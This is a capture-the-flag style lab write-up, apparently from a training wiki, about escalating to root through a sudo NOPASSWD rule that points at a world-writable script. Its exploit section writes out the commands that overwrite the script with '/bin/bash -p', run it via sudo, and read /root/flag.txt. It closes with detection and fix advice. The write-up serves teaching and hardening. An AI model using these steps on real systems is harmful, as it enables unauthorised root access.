# C03 · Station B — NOPASSWD on a world-writable script · ★★☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Next:** [[C03-Station-C-LD_PRELOAD-env_keep]]
> **Host:** `hollow-dmz-01` (`target-sudo`) · **Target:** `/opt/admin/backup.sh` (root-owned, mode `0777`)
> **The bug:** sudo's rule names a *path*; that file is world-writable, so you rewrite it first and sudo runs your code as root.

Sudo's *rule* is locked down (`/etc/sudoers.d/rtr-b-script` is `0440 root:root`); the *file* it points at isn't. Two boundaries, and the second was forgotten. This is the sudo mirror of [[C02-Station-A-Writable-Cron-Script]].

---

## 1. Exploit — do this first

```bash
labuser1@target-sudo:~$ ls -la /opt/admin/backup.sh
-rwxrwxrwx 1 root root ... /opt/admin/backup.sh
labuser1@target-sudo:~$ cat > /opt/admin/backup.sh <<'EOF'
#!/bin/bash
/bin/bash -p
EOF
labuser1@target-sudo:~$ sudo /opt/admin/backup.sh
root@target-sudo:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root)
root@target-sudo:/home/labuser1# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

| Token | What it does |
|---|---|
| `-rwxrwxrwx` / `0777` | Owner root, but **other** has `w` **and** `x` — you can overwrite it, and root can still execute it. |
| `cat > … <<'EOF'` | Rewrite the file (your own write bit; no sudo). Quoted `'EOF'` passes the body through literally. |
| `#!/bin/bash` | Shebang — the kernel re-execs bash on the file. Needs the `x` bit to run at all. |
| `/bin/bash -p` | Your payload. `-p` keeps root; belt-and-braces, since sudo already set both UIDs to 0. |
| `sudo /opt/admin/backup.sh` | The same command the admin intended — different bytes on disk now. |

One-shot (no TTY), the self-test's pattern: payload `cp /root/flag.txt /tmp/flag && chmod 644 /tmp/flag`, then `cat /tmp/flag`.

---

## 2. How you find it

```bash
labuser1@target-sudo:~$ sudo -l
    (ALL) NOPASSWD: /opt/admin/backup.sh
labuser1@target-sudo:~$ ls -la /opt/admin/backup.sh
-rwxrwxrwx 1 root root ... /opt/admin/backup.sh         # 0777 — other can write
labuser1@target-sudo:~$ ls -la /etc/sudoers.d/rtr-b-script
-r--r----- 1 root root ... /etc/sudoers.d/rtr-b-script  # 0440 — the rule is fine
```

The rule points at a specific, "safe"-looking script. The script's mode is the hole: `0777` gives *other* write.

---

## 3. Why it works

Sudo matches the *path*, never the *contents*. `execve` opens the file at call time and runs whatever bytes are on disk then. You write the file first (using the `0777` other-write bit), then invoke sudo — no race, no TOCTOU: the file simply waits with your code, and sudo (euid 0, owner `r`+`x` on the script) runs it as root.

---

## 4. Pitfalls

- **The `x` bit is load-bearing.** Mode `0666` (`rw-rw-rw-`) can't be executed by anyone, root included — sudo reports a misleading `command not found`. `0777` is the admin's mistake here because it also adds *other* `w`.
- **Start with a shebang.** `echo payload > script.sh` with no `#!` makes the kernel try the file as an ELF binary and fail; use `cat > … <<'EOF'` or `printf`.
- **The sudoers file is a red herring** — it's `0440` root, locked. Audit the whole chain, not just the first link.

---

## 5. Detect & fix

- **Detect:** every path in every sudoers command spec must be root-owned and not group/other-writable; flag any another user can write to. The path-extract + `-perm /022` scan and the `auditd -w` watch are in [[Blue-Team-Playbook]].
- **Fix:** `chown root:root /opt/admin/backup.sh` and `chmod 0755` (or `0700`). Ship sudo'd scripts via config management so an incident-night `chmod 777` is corrected on the next run. See [[Blue-Team-Playbook]].

---

## 6. What you learned

- A sudo rule is a chain of trust: the sudoers file, the script, the binaries it calls, their configs and `$PATH` — every link needs the same locks.
- Script perms matter as much as sudoers perms: a perfect `0440` rule over a `chmod 777` script is a privesc waiting to be enumerated.
- Same class as [[C02-Station-A-Writable-Cron-Script]] (writable file under a privileged trigger), different trigger — user-invoked sudo vs. the cron tick.

> Next: [[C03-Station-C-LD_PRELOAD-env_keep]] · Related: [[C02-Station-A-Writable-Cron-Script]] · [[Glossary]] · [[Blue-Team-Playbook]]
